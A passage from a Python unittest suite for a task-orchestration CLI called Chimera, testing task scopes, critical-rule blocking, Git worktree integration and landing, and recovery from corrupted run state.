            r_cap = run_cli("--root", tmp, "ready", "TASK-001", "TASK-003", "--slots", "1")
            self.assertEqual(r_cap.returncode, 0, r_cap.stdout + r_cap.stderr)
            self.assertIn("single task", r_cap.stdout)
            self.assertIn("slot cap", r_cap.stdout)

            # Bare status prints the run board
            board = run_cli("--root", tmp, "status")
            self.assertEqual(board.returncode, 0, board.stdout + board.stderr)
            self.assertIn("Chimera status", board.stdout)
            self.assertIn("Wave 1", board.stdout)
            self.assertIn("Needs you:", board.stdout)
            self.assertIn("Needs me:", board.stdout)
            self.assertIn("ready TASK-001 TASK-003", board.stdout)
            self.assertNotIn("start TASK-001 TASK-003", board.stdout)

            # Every worker assignment needs a real task.
            for role in ("engineer", "verifier"):
                missing = run_cli("--root", tmp, "brief", "--role", role)
                self.assertEqual(missing.returncode, 2)
                self.assertIn("TASK-ID", missing.stderr)

            # Verifier brief in local mode has Tested revision + --revision
            b_loc = run_cli("--root", tmp, "brief", "TASK-001", "--role", "verifier")
            self.assertEqual(b_loc.returncode, 0, b_loc.stdout + b_loc.stderr)
            self.assertIn("Tested revision:", b_loc.stdout)
            self.assertIn("--revision", b_loc.stdout)

            # Workflow-aware brief in github mode omits local observe command
            yml = (root / "chimera.yml").read_text(encoding="utf-8").replace("workflow: local", "workflow: github")
            (root / "chimera.yml").write_text(yml, encoding="utf-8")
            b_gh = run_cli("--root", tmp, "brief", "TASK-001", "--role", "verifier")
            self.assertEqual(b_gh.returncode, 0, b_gh.stdout + b_gh.stderr)
            self.assertNotIn("observe TASK-001", b_gh.stdout)

    def test_dependent_tasks_upgrade_compat_and_linear_readiness(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.assertEqual(run_cli("--root", tmp, "init", "--kind", "software").returncode, 0)
            git_init(root)
            yml = (root / "chimera.yml").read_text(encoding="utf-8")
            yml = yml.replace(
                "checks:\n",
                "checks:\n  ok-all:\n    command: [python3, -c, \"print('ok')\"]\n    covers: [\"src/**\"]\n",
            ).replace("always: []", "always: [ok-all]")
            (root / "chimera.yml").write_text(yml, encoding="utf-8")
            (root / "knowledge/features").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/features/FEAT-001.md").write_text(
                "---\nid: FEAT-001\ntype: feature\ntitle: Core\nsummary: Core.\nstatus: active\nowner: lead\n---\n",
                encoding="utf-8",
            )
            # 1. No-owns dependent task (1.2.0 compat)
            (root / "knowledge/tasks/TASK-001-t1.md").write_text(
                "---\nid: TASK-001\ntype: task\ntitle: T1\nsummary: T1.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: T1.\nimplements: [FEAT-001]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: OK.\n  method: automated\n  check: ok-all\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/tasks/TASK-002-t2.md").write_text(
                "---\nid: TASK-002\ntype: task\ntitle: T2\nsummary: T2.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: T2.\nimplements: [FEAT-001]\ndepends_on: [TASK-001]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: OK.\n  method: automated\n  check: ok-all\n---\n",
                encoding="utf-8",
            )
            (root / "src").mkdir()
            (root / "src/a.txt").write_text("a1\n", encoding="utf-8")
            git_commit_all(root, "base")

            self.assertEqual(run_cli("--root", tmp, "start", "TASK-001").returncode, 0)
            (root / "src/a.txt").write_text("a2\n", encoding="utf-8")
            self.assertEqual(run_cli("--root", tmp, "finish", "TASK-001").returncode, 0)
            self.assertEqual(run_cli("--root", tmp, "start", "TASK-002").returncode, 0)
            (root / "src/b.txt").write_text("b1\n", encoding="utf-8")
            r_t2 = run_cli("--root", tmp, "finish", "TASK-002")
            self.assertEqual(r_t2.returncode, 0, r_t2.stdout + r_t2.stderr)

            # 2. T4 extends T3's owned module (with manual AC on T3) -> must NOT dead-end!
            (root / "knowledge/tasks/TASK-003-core.md").write_text(
                "---\nid: TASK-003\ntype: task\ntitle: Core\nsummary: Core.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Core.\nimplements: [FEAT-001]\nowns: [\"src/core/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: OK.\n  method: automated\n  check: ok-all\n"
                "- id: AC-2\n  source: [FEAT-001]\n  expect: Manual.\n  method: manual\n  role: product-owner\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/tasks/TASK-004-ext.md").write_text(
                "---\nid: TASK-004\ntype: task\ntitle: Ext\nsummary: Ext.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Ext.\nimplements: [FEAT-001]\ndepends_on: [TASK-003]\nowns: [\"src/core/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: OK.\n  method: automated\n  check: ok-all\n---\n",
                encoding="utf-8",
            )
            self.assertEqual(run_cli("--root", tmp, "start", "TASK-003").returncode, 0)
            (root / "src/core").mkdir()
            (root / "src/core/x.txt").write_text("v1\n", encoding="utf-8")
            self.assertEqual(run_cli("--root", tmp, "observe", "TASK-003", "AC-2", "pass", "ok").returncode, 0)
            self.assertEqual(run_cli("--root", tmp, "finish", "TASK-003").returncode, 0)

            # Adding a new acceptance test for another task must NOT make TASK-003 stale!
            (root / "tests/acceptance").mkdir(parents=True)
            (root / "tests/acceptance/test_other.py").write_text("assert True\n", encoding="utf-8")
            st3 = run_cli("--root", tmp, "status", "TASK-003")
            self.assertIn("current", st3.stdout)

            self.assertEqual(run_cli("--root", tmp, "start", "TASK-004").returncode, 0)
            (root / "src/core/x.txt").write_text("v2\n", encoding="utf-8")
            r_t4 = run_cli("--root", tmp, "finish", "TASK-004")
            self.assertEqual(r_t4.returncode, 0, r_t4.stdout + r_t4.stderr)

    def test_owns_finish_catches_unowned_out_of_scope_edits(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.assertEqual(run_cli("--root", tmp, "init", "--kind", "software").returncode, 0)
            git_init(root)
            yml = (root / "chimera.yml").read_text(encoding="utf-8")
            yml = yml.replace(
                "checks:\n",
                "checks:\n  ok-a:\n    command: [python3, -c, \"print('ok')\"]\n    covers: [\"src/a/**\"]\n",
            ).replace("always: []", "always: [ok-a]")
            (root / "chimera.yml").write_text(yml, encoding="utf-8")
            (root / "knowledge/components").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/components/ARCH-001.md").write_text(
                "---\nid: ARCH-001\ntype: component\ntitle: Core\nsummary: Core.\nstatus: active\nowner: eng\npaths: [\"lib/**\"]\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/features").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/features/FEAT-001.md").write_text(
                "---\nid: FEAT-001\ntype: feature\ntitle: A\nsummary: A.\nstatus: active\nowner: lead\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/tasks/TASK-001-a.md").write_text(
                "---\nid: TASK-001\ntype: task\ntitle: A\nsummary: A.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: A.\nimplements: [FEAT-001]\nowns: [\"src/a/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: OK.\n  method: automated\n  check: ok-a\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/tasks/TASK-002-b.md").write_text(
                "---\nid: TASK-002\ntype: task\ntitle: B\nsummary: B.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: B.\nimplements: [FEAT-001]\nowns: [\"src/b/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: OK.\n  method: automated\n  check: ok-a\n---\n",
                encoding="utf-8",
            )
            (root / "lib").mkdir()
            (root / "lib/core.txt").write_text("v1\n", encoding="utf-8")
            git_commit_all(root, "base")

            # Must-fix #1: Unstarted sibling TASK-002 (proposed/ready, no start.json) MUST NOT hide edits to src/b/!
            self.assertEqual(run_cli("--root", tmp, "start", "TASK-001").returncode, 0)
            (root / "src/a").mkdir(parents=True)
            (root / "src/a/ok.py").write_text("1\n", encoding="utf-8")
            (root / "src/b").mkdir(parents=True)
            (root / "src/b/sibling.py").write_text("2\n", encoding="utf-8")
            r_unstarted_sib = run_cli("--root", tmp, "finish", "TASK-001")
            self.assertEqual(r_unstarted_sib.returncode, 1, r_unstarted_sib.stdout + r_unstarted_sib.stderr)
            self.assertIn("changed outside owns", r_unstarted_sib.stdout)
            self.assertIn("src/b/sibling.py", r_unstarted_sib.stdout)

            # Active TASK-001 editing unowned files outside owns: MUST be caught (out-of-owns + uncovered + ARCH-001 drift!)
            (root / "lib/core.txt").write_text("v2\n", encoding="utf-8")
            (root / "deploy").mkdir()
            (root / "deploy/new.sh").write_text("#!/bin/sh\n", encoding="utf-8")
            (root / "src/b/sibling.py").unlink()
            self.assertEqual(run_cli("--root", tmp, "start", "TASK-002").returncode, 0)
            (root / "src/b/sibling.py").write_text("2\n", encoding="utf-8")
            r_bad = run_cli("--root", tmp, "finish", "TASK-001")
            self.assertEqual(r_bad.returncode, 1, r_bad.stdout + r_bad.stderr)
            self.assertIn("UNVERIFIED", r_bad.stdout)
            self.assertIn("changed outside owns", r_bad.stdout)
            self.assertIn("lib/core.txt", r_bad.stdout)
            self.assertIn("deploy/new.sh", r_bad.stdout)
            self.assertIn("ARCH-001", r_bad.stdout)

            # Revert unowned edits -> active TASK-001 exempts started sibling TASK-002's src/b/sibling.py and passes!
            (root / "lib/core.txt").write_text("v1\n", encoding="utf-8")
            (root / "deploy/new.sh").unlink()
            r_ok = run_cli("--root", tmp, "finish", "TASK-001")
            self.assertEqual(r_ok.returncode, 0, r_ok.stdout + r_ok.stderr)

            # Once TASK-001 is accepted, a later unrelated edit to lib/core.txt MUST leave TASK-001 current (status & finish agree)!
            (root / "lib/core.txt").write_text("v3\n", encoding="utf-8")
            st_cur = run_cli("--root", tmp, "status", "TASK-001")
            self.assertIn("current", st_cur.stdout)
            r_refin = run_cli("--root", tmp, "finish", "TASK-001")
            self.assertEqual(r_refin.returncode, 0, r_refin.stdout + r_refin.stderr)

    def test_vanished_integration_recovery_land_abort_and_observe_order(self):
        with tempfile.TemporaryDirectory() as tmp:
            td = Path(tmp)
            repo = td / "repo"
            repo.mkdir()
            self.assertEqual(run_cli("--root", str(repo), "init", "--kind", "software").returncode, 0)
            git_init(repo)
            yml = (repo / "chimera.yml").read_text(encoding="utf-8")
            yml = yml.replace(
                "checks:\n",
                "checks:\n  ok-src:\n    command: [python3, -c, \"print('ok')\"]\n    covers: [\"src/**\"]\n",
            ).replace("always: []", "always: [ok-src]")
            (repo / "chimera.yml").write_text(yml, encoding="utf-8")
            (repo / "knowledge/features").mkdir(parents=True, exist_ok=True)
            (repo / "knowledge/features/FEAT-001.md").write_text(
                "---\nid: FEAT-001\ntype: feature\ntitle: F\nsummary: F.\nstatus: active\nowner: lead\n---\n",
                encoding="utf-8",
            )
            (repo / "knowledge/tasks/TASK-001.md").write_text(
                "---\nid: TASK-001\ntype: task\ntitle: T1\nsummary: T1.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\nowns: [\"src/a/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: OK.\n  method: automated\n  check: ok-src\n"
                "- id: AC-2\n  source: [FEAT-001]\n  expect: Trial.\n  method: manual\n  role: product-owner\n---\n",
                encoding="utf-8",
            )
            (repo / "knowledge/tasks/TASK-002.md").write_text(
                "---\nid: TASK-002\ntype: task\ntitle: T2\nsummary: T2.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\nowns: [\"src/b/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: OK.\n  method: automated\n  check: ok-src\n---\n",
                encoding="utf-8",
            )
            git_commit_all(repo, "base")
            self.assertEqual(run_cli("--root", str(repo), "start", "TASK-001", "TASK-002").returncode, 0)

            wt1, wt2 = td / "wt1", td / "wt2"
            subprocess.run(["git", "worktree", "add", "-q", "-b", "eng/t1", str(wt1)], cwd=repo, check=True)
            subprocess.run(["git", "worktree", "add", "-q", "-b", "eng/t2", str(wt2)], cwd=repo, check=True)
            (wt1 / "src/a").mkdir(parents=True)
            (wt1 / "src/a/one.py").write_text("a = 1\n", encoding="utf-8")
            git_commit_all(wt1, "t1")
            # Ignored files in a caller-owned worktree must not prevent integration or landing
            (wt1 / "src/a/__pycache__").mkdir()
            (wt1 / "src/a/__pycache__/one.cpython-314.pyc").write_bytes(b"pyc")
            (wt2 / "src/b").mkdir(parents=True)
            (wt2 / "src/b/two.py").write_text("b = 2\n", encoding="utf-8")
            git_commit_all(wt2, "t2")

            self.assertEqual(run_cli("--root", str(repo), "integrate", str(wt1), "--task", "TASK-001").returncode, 0)

            # Must-fix #4: brief warns & observe blocks while TASK-001 is unlanded
            bv = run_cli("--root", str(repo), "brief", "TASK-001", "--role", "verifier")
            self.assertIn("land", bv.stdout)
            obs_pre = run_cli("--root", str(repo), "observe", "TASK-001", "AC-2", "pass", "early")
            self.assertEqual(obs_pre.returncode, 2)
            self.assertIn("unlanded run", obs_pre.stderr)

            # Must-fix #3: delete integration checkout dir -> next integrate re-attaches without losing TASK-001!
            run_data = parallel_run.load_run(repo)
            import shutil
            shutil.rmtree(run_data["integration_path"])
            self.assertEqual(run_cli("--root", str(repo), "integrate", str(wt2), "--task", "TASK-002").returncode, 0)

            # Must-fix #6: moving main HEAD blocks land with land --abort hint; abort cleans up without touching wt1/wt2
            (repo / "README.md").write_text("# Updated on main\n", encoding="utf-8")
            subprocess.run(["git", "add", "README.md"], cwd=repo, check=True)
            subprocess.run(["git", "commit", "-q", "-m", "main moved"], cwd=repo, check=True)
            l_moved = run_cli("--root", str(repo), "land")
            self.assertEqual(l_moved.returncode, 2)
            self.assertIn("land --abort", l_moved.stderr)
            l_abort = run_cli("--root", str(repo), "land", "--abort")
            self.assertEqual(l_abort.returncode, 0, l_abort.stdout + l_abort.stderr)
            self.assertIsNone(parallel_run.load_run(repo))
            self.assertTrue(wt1.is_dir())
            self.assertTrue(wt2.is_dir())

            # Re-integrate both onto new HEAD -> land -> observe with post-land revision -> wave finish VERIFIED!
            self.assertEqual(run_cli("--root", str(repo), "integrate", str(wt1), "--task", "TASK-001").returncode, 0)
            self.assertEqual(run_cli("--root", str(repo), "integrate", str(wt2), "--task", "TASK-002").returncode, 0)
            l_ok = run_cli("--root", str(repo), "land")
            self.assertEqual(l_ok.returncode, 0, l_ok.stdout + l_ok.stderr)
            self.assertTrue((repo / "src/a/one.py").is_file())
            self.assertTrue((repo / "src/b/two.py").is_file())
            self.assertTrue((wt1 / "src/a/__pycache__/one.cpython-314.pyc").is_file(), "ignored files must survive")
            self.assertTrue(wt2.is_dir())

            bv_post = run_cli("--root", str(repo), "brief", "TASK-001", "--role", "verifier")
            rev_m = re.search(r"Tested revision: ([0-9a-f]{12})", bv_post.stdout)
            self.assertIsNotNone(rev_m, bv_post.stdout)
            obs_ok = run_cli(
                "--root", str(repo), "observe", "TASK-001", "AC-2", "pass", "verified post-land",
                "--by", "verifier", "--revision", rev_m.group(1),
            )
            self.assertEqual(obs_ok.returncode, 0, obs_ok.stdout + obs_ok.stderr)
            fin = run_cli("--root", str(repo), "finish", "TASK-001", "TASK-002")
            self.assertEqual(fin.returncode, 0, fin.stdout + fin.stderr)

    def test_critical_rule_blocks_nongit_and_edit_bypass_plus_cli_nits(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.assertEqual(run_cli("--root", tmp, "init", "--kind", "software").returncode, 0)
            yml = (root / "chimera.yml").read_text(encoding="utf-8")
            yml = yml.replace(
                "checks:\n",
                "checks:\n  ok-src:\n    command: [python3, -c, \"print('ok')\"]\n    covers: [\"src/**\"]\n",
            ).replace("always: []", "always: [ok-src]")
            (root / "chimera.yml").write_text(yml, encoding="utf-8")
            (root / "knowledge/rules").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/rules/RULE-001.md").write_text(
                "---\nid: RULE-001\ntype: rule\ntitle: Billing\nsummary: Billing.\nstatus: active\nowner: sec\n"
                "authority: Sec\nsource: Pol\ncritical: true\npaths: [\"src/billing/**\"]\n---\n",
                encoding="utf-8",
            )
            (root / "src/billing").mkdir(parents=True)
            (root / "src/billing/calc.py").write_text("x = 1\n", encoding="utf-8")

            # Must-fix #5a: Outside Git, critical path rule MUST still block direct finish
            r_ng = run_cli("--root", tmp, "finish")
            self.assertEqual(r_ng.returncode, 1, r_ng.stdout + r_ng.stderr)
            self.assertIn("critical rule RULE-001", r_ng.stdout)

            # Must-fix #5b: Inside Git, editing RULE-001.md alongside src/billing/calc.py MUST NOT bypass block
            git_init(root)
            git_commit_all(root, "base")
            (root / "src/billing/calc.py").write_text("x = 2\n", encoding="utf-8")
            (root / "knowledge/rules/RULE-001.md").write_text(
                (root / "knowledge/rules/RULE-001.md").read_text(encoding="utf-8") + "\nNote.\n",
                encoding="utf-8",
            )
            r_bypass = run_cli("--root", tmp, "finish")
            self.assertEqual(r_bypass.returncode, 1, r_bypass.stdout + r_bypass.stderr)
            self.assertIn("critical rule RULE-001", r_bypass.stdout)

            # Nits: new rule --owns fails without creating file; broad wildcards warned; impact abs path works
            r_new_bad = run_cli("--root", tmp, "new", "rule", "Bad Rule", "--owns", "src/**")
            self.assertEqual(r_new_bad.returncode, 2)
            self.assertFalse((root / "knowledge/rules/RULE-002-bad-rule.md").exists())

            (root / "knowledge/rules/RULE-002.md").write_text(
                "---\nid: RULE-002\ntype: rule\ntitle: Wild\nsummary: Wild.\nstatus: active\nowner: sec\n"
                "authority: Sec\nsource: Pol\npaths: [\"**/*\", \"?*\"]\n---\n",
                encoding="utf-8",
            )
            val = run_cli("--root", tmp, "validate")
            self.assertIn("RULE-002", val.stdout + val.stderr)
            self.assertIn("blanket wildcard", val.stdout + val.stderr)

            imp_abs = run_cli("--root", tmp, "impact", "--path", str((root / "src/billing/calc.py").resolve()))
            self.assertEqual(imp_abs.returncode, 0, imp_abs.stdout + imp_abs.stderr)
            self.assertIn("RULE-001", imp_abs.stdout)

            # Corrupt run.json yields clean error (no KeyError) and land --abort clears it
            run_file = root / ".chimera/local/run.json"
            run_file.parent.mkdir(parents=True, exist_ok=True)
            run_file.write_text('{"bad": true}\n', encoding="utf-8")
            st_bad = run_cli("--root", tmp, "status")
            self.assertEqual(st_bad.returncode, 2)
            self.assertNotIn("KeyError", st_bad.stderr)
            self.assertEqual(run_cli("--root", tmp, "land", "--abort").returncode, 0)
            self.assertFalse(run_file.exists())

            # impact --path ../outside escapes root and must be rejected; land --abort --commit rejected
            self.assertEqual(run_cli("--root", tmp, "impact", "--path", "../escape.py").returncode, 2)
            self.assertEqual(run_cli("--root", tmp, "land", "--abort", "--commit").returncode, 2)

    def test_round2_legacy_120_owns_upgrade_and_hollow_integration_dir_and_finish_pre_land(self):
        with tempfile.TemporaryDirectory() as tmp:
            td = Path(tmp)
            repo = td / "repo"
            repo.mkdir()
            self.assertEqual(run_cli("--root", str(repo), "init", "--kind", "software").returncode, 0)
            git_init(repo)
            yml = (repo / "chimera.yml").read_text(encoding="utf-8")
            yml = yml.replace(
                "checks:\n",
                "checks:\n  ok-src:\n    command: [python3, -c, \"print('ok')\"]\n    covers: [\"src/**\"]\n",
            ).replace("always: []", "always: [ok-src]")
            (repo / "chimera.yml").write_text(yml, encoding="utf-8")
            (repo / "knowledge/features").mkdir(parents=True, exist_ok=True)
            (repo / "knowledge/features/FEAT-001.md").write_text(
                "---\nid: FEAT-001\ntype: feature\ntitle: F\nsummary: F.\nstatus: active\nowner: lead\n---\n",
                encoding="utf-8",
            )
            (repo / "knowledge/tasks/TASK-001.md").write_text(
                "---\nid: TASK-001\ntype: task\ntitle: LegacyOwns\nsummary: Legacy.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\nowns: [\"src/a/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: Ok.\n  method: automated\n  check: ok-src\n"
                "- id: AC-2\n  source: [FEAT-001]\n  expect: Manual.\n  method: manual\n  role: product-owner\n---\n",
                encoding="utf-8",
            )
            (repo / "knowledge/tasks/TASK-002.md").write_text(
                "---\nid: TASK-002\ntype: task\ntitle: Next\nsummary: Next.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\ndepends_on: [TASK-001]\nowns: [\"src/b/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: Ok.\n  method: automated\n  check: ok-src\n---\n",
                encoding="utf-8",
            )
            git_commit_all(repo, "base")

            # Simulate a 1.2.0 start.json (no 'schema' key and no 'owns' inside saved contract)
            self.assertEqual(run_cli("--root", str(repo), "start", "TASK-001").returncode, 0)
            start_json_path = repo / ".chimera/local/work/TASK-001/start.json"
            sdata = json.loads(start_json_path.read_text(encoding="utf-8"))
            sdata.pop("schema", None)
            sdata["contract"].pop("owns", None)
            start_json_path.write_text(json.dumps(sdata, indent=2), encoding="utf-8")

            (repo / "src/a").mkdir(parents=True)
            (repo / "src/a/one.py").write_text("a = 1\n", encoding="utf-8")
            self.assertEqual(run_cli("--root", str(repo), "observe", "TASK-001", "AC-2", "pass", "ok").returncode, 0)
            r_fin = run_cli("--root", str(repo), "finish", "TASK-001")
            self.assertEqual(r_fin.returncode, 0, r_fin.stdout + r_fin.stderr)
            st1 = run_cli("--root", str(repo), "status", "TASK-001")
            self.assertIn("current", st1.stdout)
            self.assertEqual(run_cli("--root", str(repo), "ready", "TASK-002").returncode, 0)

            # Must-fix #4: hollow non-empty integration directory MUST NOT commit onto main!
            (repo / "knowledge/tasks/TASK-003.md").write_text(
                "---\nid: TASK-003\ntype: task\ntitle: T3\nsummary: T3.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\nowns: [\"src/c/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: Ok.\n  method: automated\n  check: ok-src\n---\n",
                encoding="utf-8",
            )
            git_commit_all(repo, "before wave 2")
            self.assertEqual(run_cli("--root", str(repo), "start", "TASK-002", "TASK-003").returncode, 0)
            git_commit_all(repo, "started wave 2")
            main_head_before = subprocess.run(["git", "rev-parse", "HEAD"], cwd=repo, capture_output=True, text=True).stdout.strip()

            wt2, wt3 = td / "wt2", td / "wt3"
            subprocess.run(["git", "worktree", "add", "-q", "-b", "eng/t2", str(wt2)], cwd=repo, check=True)
            subprocess.run(["git", "worktree", "add", "-q", "-b", "eng/t3", str(wt3)], cwd=repo, check=True)
            (wt2 / "src/b").mkdir(parents=True)
            (wt2 / "src/b/b.py").write_text("b = 1\n", encoding="utf-8")
            git_commit_all(wt2, "t2")
            (wt3 / "src/c").mkdir(parents=True)
            (wt3 / "src/c/c.py").write_text("c = 1\n", encoding="utf-8")
            git_commit_all(wt3, "t3")

            self.assertEqual(run_cli("--root", str(repo), "integrate", str(wt2), "--task", "TASK-002").returncode, 0)
            # Should-fix: finish before land MUST be refused!
            fin_early = run_cli("--root", str(repo), "finish", "TASK-002")
            self.assertEqual(fin_early.returncode, 2)
            self.assertIn("unlanded run", fin_early.stderr)

            # Corrupt integration checkout into a hollow non-empty directory (remove .git file)
            run_data = parallel_run.load_run(repo)
            ipath = Path(run_data["integration_path"])
            (ipath / ".git").unlink()
            r_hollow = run_cli("--root", str(repo), "integrate", str(wt3), "--task", "TASK-003")
            self.assertEqual(r_hollow.returncode, 2, r_hollow.stdout + r_hollow.stderr)
            self.assertIn("not a valid linked Git worktree", r_hollow.stderr)
            # Main HEAD MUST NOT have moved!
            main_head_after = subprocess.run(["git", "rev-parse", "HEAD"], cwd=repo, capture_output=True, text=True).stdout.strip()
            self.assertEqual(main_head_before, main_head_after)

    def test_round3_finished_sibling_cannot_hide_edits_and_direct_edit_keeps_accepted_current(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.assertEqual(run_cli("--root", tmp, "init", "--kind", "software").returncode, 0)
            git_init(root)
            yml = (root / "chimera.yml").read_text(encoding="utf-8")
            yml = yml.replace(
                "checks:\n",
                "checks:\n  ok-a:\n    command: [python3, -c, \"print('ok')\"]\n    covers: [\"src/a/**\", \"lib/**\"]\n"
                "  ok-bill:\n    command: [python3, -c, \"print('ok')\"]\n    covers: [\"src/billing/**\"]\n",
            ).replace("always: []", "always: [ok-a]")
            (root / "chimera.yml").write_text(yml, encoding="utf-8")
            (root / "knowledge/features").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/features/FEAT-001.md").write_text(
                "---\nid: FEAT-001\ntype: feature\ntitle: F\nsummary: F.\nstatus: active\nowner: lead\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/rules").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/rules/RULE-001.md").write_text(
                "---\nid: RULE-001\ntype: rule\ntitle: Billing\nsummary: Billing.\nstatus: active\nowner: sec\n"
                "authority: Sec\nsource: Pol\ncritical: true\npaths: [\"src/billing/**\"]\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/tasks/TASK-002-bill.md").write_text(
                "---\nid: TASK-002\ntype: task\ntitle: Bill\nsummary: Bill.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\nowns: [\"src/billing/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: Ok.\n  method: automated\n  check: ok-bill\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/tasks/TASK-001-a.md").write_text(
                "---\nid: TASK-001\ntype: task\ntitle: A\nsummary: A.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\nowns: [\"src/a/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: Ok.\n  method: automated\n  check: ok-a\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/tasks/TASK-003-dep.md").write_text(
                "---\nid: TASK-003\ntype: task\ntitle: Dep\nsummary: Dep.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\ndepends_on: [TASK-002]\nowns: [\"src/c/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: Ok.\n  method: automated\n  check: ok-a\n---\n",
                encoding="utf-8",
            )
            (root / "lib").mkdir()
            (root / "lib/core.txt").write_text("v1\n", encoding="utf-8")
            git_commit_all(root, "base")

            # Finish TASK-002 -> accepted, then commit before routine direct edit to lib/core.txt
            self.assertEqual(run_cli("--root", tmp, "start", "TASK-002").returncode, 0)
            (root / "src/billing").mkdir(parents=True)
            (root / "src/billing/calc.txt").write_text("v1\n", encoding="utf-8")
            self.assertEqual(run_cli("--root", tmp, "finish", "TASK-002").returncode, 0)
            git_commit_all(root, "task 2 accepted")

            # Must-fix #2 (r3_stale): routine direct edit to lib/core.txt + direct finish keeps TASK-002 current & TASK-003 ready!
            (root / "lib/core.txt").write_text("v2\n", encoding="utf-8")
            fin_dir = run_cli("--root", tmp, "finish")
            self.assertEqual(fin_dir.returncode, 0, fin_dir.stdout + fin_dir.stderr)
            st2 = run_cli("--root", tmp, "status", "TASK-002")
            self.assertIn("current", st2.stdout)
            self.assertEqual(run_cli("--root", tmp, "ready", "TASK-003").returncode, 0)

            # Mark TASK-002 delivered; later TASK-001 tampering with src/billing/* MUST be caught!
            set_field(root / "knowledge/tasks/TASK-002-bill.md", "delivery", {"ref": "rel-1"})
            self.assertEqual(run_cli("--root", tmp, "move", "TASK-002", "delivered").returncode, 0)

            self.assertEqual(run_cli("--root", tmp, "start", "TASK-001").returncode, 0)
            (root / "src/a").mkdir(parents=True)
            (root / "src/a/ok.py").write_text("1\n", encoding="utf-8")
            (root / "src/billing/calc.txt").write_text("tampered\n", encoding="utf-8")
            (root / "src/billing/backdoor.txt").write_text("evil\n", encoding="utf-8")
            r_tamper = run_cli("--root", tmp, "finish", "TASK-001")
            self.assertEqual(r_tamper.returncode, 1, r_tamper.stdout + r_tamper.stderr)
            self.assertIn("UNVERIFIED", r_tamper.stdout)
            self.assertIn("changed outside owns", r_tamper.stdout)
            self.assertIn("src/billing/calc.txt", r_tamper.stdout)
            self.assertIn("src/billing/backdoor.txt", r_tamper.stdout)
            self.assertIn("RULE-001", r_tamper.stdout)

    def test_round4_cancelled_sibling_revokes_exemption_and_partial_overlap_dep_blocks(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.assertEqual(run_cli("--root", tmp, "init", "--kind", "software").returncode, 0)
            git_init(root)
            yml = (root / "chimera.yml").read_text(encoding="utf-8")
            yml = yml.replace(
                "checks:\n",
                "checks:\n  ok-src:\n    command: [python3, -c, \"print('ok')\"]\n    covers: [\"src/**\"]\n",
            ).replace("always: []", "always: [ok-src]")
            (root / "chimera.yml").write_text(yml, encoding="utf-8")
            (root / "knowledge/features").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/features/FEAT-001.md").write_text(
                "---\nid: FEAT-001\ntype: feature\ntitle: F\nsummary: F.\nstatus: active\nowner: lead\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/rules").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/rules/RULE-001.md").write_text(
                "---\nid: RULE-001\ntype: rule\ntitle: Deploy\nsummary: Deploy.\nstatus: active\nowner: sec\n"
                "authority: Sec\nsource: Pol\ncritical: true\npaths: [\"deploy/**\"]\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/components").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/components/ARCH-001.md").write_text(
